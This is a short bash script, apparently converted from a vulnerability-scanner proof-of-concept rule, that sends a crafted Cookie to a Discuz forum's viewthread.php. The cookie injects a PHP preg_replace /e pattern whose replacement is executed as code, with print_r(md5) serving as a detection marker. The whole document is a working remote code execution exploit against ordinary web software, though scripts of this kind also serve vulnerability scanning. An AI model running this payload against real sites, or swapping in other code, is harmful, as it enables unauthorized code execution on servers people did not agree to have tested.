#!/bin/bash
# Converted from pocs\discuz-wooyun-2010-080723.yml

rand=$(( $RANDOM % (210000000 - 200000000) + 200000000 ))

echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/viewthread.php?tid=10" "Cookie:GLOBALS%5B_DCACHE%5D%5Bsmilies%5D%5Bsearcharray%5D=/.*/eui; GLOBALS%5B_DCACHE%5D%5Bsmilies%5D%5Breplacearray%5D=print_r(md5($rand));"
